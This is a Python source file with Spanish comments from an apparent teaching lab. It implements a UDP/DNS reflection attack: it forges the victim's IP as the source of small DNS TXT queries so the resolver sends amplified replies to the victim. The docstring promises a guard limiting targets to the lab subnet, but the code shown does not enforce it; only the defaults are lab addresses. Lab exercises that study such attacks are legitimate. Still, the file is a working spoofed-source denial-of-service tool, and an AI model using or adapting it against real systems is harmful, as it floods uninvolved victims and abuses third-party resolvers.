"""Generador de reflexión UDP para el Caso 6 (solo dentro del lab).

Envía consultas pequeñas al resolver con la IP de origen FALSIFICADA = la
víctima (otro nodo del lab). El resolver responde (amplificado) a la víctima,
que recibe tráfico que no solicitó. Bajo ``guard``: tanto el origen (víctima)
como el destino (resolver) deben estar dentro de 192.168.50.0/24; nunca se
apunta a terceros. Reproduce el patrón de reflexión a escala acotada, como
permite la guía para ambientes aislados.
"""
from __future__ import annotations

import argparse
import random
import sys

from ..net import build_dns_query
from .sender import RawSender


def reflect(victim: str, resolver: str, rate: float, count: int,
            txid_base: int | None = None) -> int:
    """``txid_base``: si se da, ``dns.id`` = ``txid_base + i`` (marcador de fase en Wireshark).
    Los ids aleatorios usan 15 bits (< 0x8000), así el rango alto queda reservado a marcadores."""
    rng = random.Random(6)
    duration = max(1.0, count / rate + 2.0)
    with RawSender(pps=rate, duration_s=duration) as tx:
        for i in range(count):
            sport = rng.randint(1024, 65000)
            txid = ((txid_base + i) & 0xFFFF) if txid_base is not None else rng.getrandbits(15)
            # Consulta pequeña; el resolver amplifica la respuesta hacia la víctima.
            pkt = build_dns_query(victim, resolver, sport, "demo.lab.internal", "TXT", txid=txid)
            tx.send(pkt, victim, resolver)
    return count


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="netlab.tools.udp_reflect")
    ap.add_argument("--victim", default="192.168.50.10", help="IP (del lab) suplantada como origen")
    ap.add_argument("--resolver", default="192.168.50.53")
    ap.add_argument("--rate", type=float, default=20.0)
    ap.add_argument("--count", type=int, default=60)
    ap.add_argument("--txid-base", type=lambda x: int(x, 0), default=None,
                    help="dns.id inicial (marcador de fase), p. ej. 0xf000")
    args = ap.parse_args(argv)
    n = reflect(args.victim, args.resolver, args.rate, args.count, txid_base=args.txid_base)
    print(f"[udp_reflect] {n} consultas falsificadas (víctima={args.victim}) -> {args.resolver}", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
